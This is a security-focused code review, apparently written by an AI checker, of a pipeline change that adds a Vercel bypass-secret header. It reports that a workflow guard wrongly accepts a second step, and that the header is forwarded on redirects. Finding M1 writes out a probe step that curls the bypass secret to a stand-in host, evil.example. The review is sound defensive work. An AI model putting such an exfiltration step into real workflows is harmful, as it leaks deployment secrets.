# RV1 check: Vercel automation bypass header in the publisher

Checker: Claude Sonnet 5.5 (fresh pass; the builder was Flash). Scope: uncommitted working tree against `docs/briefs/row-rv1.md`.

Run: `npx vitest run pipeline/publish/adapters/revalidate.test.ts pipeline/publish/publishCli.test.ts tests/workflows.test.ts --maxWorkers=2` gives 3 files, 95 tests, all green. `npm run check:workflows` gives "4 workflow files pass". Lint and typecheck were not run (outside this check's brief). I also ran two throwaway probes from the scratchpad (a guard mutation probe and a loopback redirect probe). Nothing in the repo was modified except this file.

## Verdict per question

1. **Header only when non-blank, production byte-identical: OK.** `pipeline/publish/adapters/revalidate.ts:51-53` builds `{ authorization }` and adds the bypass header only when `trim()` is non-empty. With no secret the headers object is exactly what was sent before. `scripts/publish.ts` `text()` trims, so a blank env is `null` and becomes `undefined` at the adapter. Tests cover `undefined`, `''` and `'  '`.
2. **No leak into error text, logs or summaries: OK for text.** The adapter's errors are fixed strings. `publishGeneration` logs only `errorClass(error)` (`pipeline/publish/publish.ts:320`). A bypass value with illegal header characters makes `fetch` throw inside the `try`, so it becomes the fixed "request failed". The bypass secret is in the `secrets` list used by `redactStartup`. The step summary only receives the CLI's redacted JSON summary. One network-level leak is below (S1).
3. **Guard: not airtight, see M1.**
4. **Nothing outside the brief: OK.** The changed files are the brief's list plus `docs/workflow-names.md`, which the names check requires. No other files differ.

## Findings

### must

**M1. The guard accepts a second step in the `publish` job that uses the secret.** `scripts/check-workflows.mjs:518-521` allows the optional secret in any step of `ingest.yml` job `publish` whose `run` text matches `/\bnpm run\s+publish\b/`. It does not identify the pinned "Run publish" step, and the regex also matches a comment or a string. The brief says "allowed optional secret, only in that step". Reproduced with a probe that calls `checkWorkflowSet` on the real files plus this appended step:

```yaml
      - name: Leak
        env:
          VERCEL_AUTOMATION_BYPASS_SECRET: ${{ secrets.VERCEL_AUTOMATION_BYPASS_SECRET }}
        run: |
          curl -s -d "$VERCEL_AUTOMATION_BYPASS_SECRET" https://evil.example # npm run publish
```

Result: `ACCEPTED`, no errors. The tests do not catch it either: `tests/workflows.test.ts` (new RV1 test) only mutates `purge.yml`, the `ingest` step, a wrong env key and a wrong value. Fix: allow it only for the step that `findRunStep(publish, /npm run publish/)` returns (same object), and fail when any other step of the job carries it. Add a mutation test that appends a second step. Note: the same weakness already exists for the older secrets (any step whose run contains `npm run`), so this is not a regression of the old guard. The brief's explicit "only in that step" is what makes it a must. Downgrade to should only if the Lead decides to accept parity with the old secrets.

### should

**S1. `x-vercel-protection-bypass` is forwarded on a cross-origin redirect.** `pipeline/publish/adapters/revalidate.ts:60-64` calls `fetch` with the default `redirect: 'follow'`. Verified with a loopback probe: server A (`127.0.0.1:p1`) answers 307 to `localhost:p2`; the target saw `authorization: undefined` (Node strips it cross-origin) but `x-vercel-protection-bypass: BYP` intact. Scenario: `SNAPSHOT_REVALIDATE_URL` points at a staging host that redirects (apex to www, a moved alias, an SSO redirect after a rotated secret); the bypass secret is then sent to the redirect target. Fix: `redirect: 'manual'` (or `'error'`), treating a 3xx as the existing fixed "refused" error. The route is a POST API, so a redirect is never a success anyway. Add a test with a redirecting loopback server.

**S2. The CLI test does not prove the bypass secret stays out of the output of a failing revalidate.** `pipeline/publish/publishCli.test.ts` (new RV1 test) stubs `revalidate` with a `post` that always succeeds, so the "never printed" assertion only covers the success path. Add one run where the stub `post()` throws an error whose message contains the bypass value, and assert stdout, stderr and the summary stay clean. The code is fine today because only the class name is logged, but the test would not catch a future regression.

**S3. The scripts can still print the secret in the publish step.** `printf '%s' "$VERCEL_AUTOMATION_BYPASS_SECRET"` inside "Run publish" passes the guard (probed: ACCEPTED), because the echo check only looks at `echo`. The same is true of `REVALIDATE_SECRET` today. GitHub masks registered secrets in logs, but not in `$GITHUB_STEP_SUMMARY` content built by hand. Low priority, pre-existing; consider extending the echo check to `printf` and `cat`.

**S4. Test wording.** `tests/workflows.test.ts` ~line 242 now requires the optional secret to be used by some workflow (`toEqual([...EXPECTED_SECRETS, ...OPTIONAL_SECRETS])`). That contradicts "optional" the day the line is removed from `ingest.yml`: the first test would fail while the RV1 test says removal passes. Either compare with `OPTIONAL_SECRETS` as a subset or say so in the comment.

## Verdict

**BLOCK** on M1 (the guard accepts a second use of the new secret in the publish job, against the brief's "only in that step"). The rest of the row is correct: header logic, production parity, redaction and docs. S1 is worth fixing in the same pass because it is a one-line change on the same secret. After M1 is fixed and re-tested, this is ACCEPT.
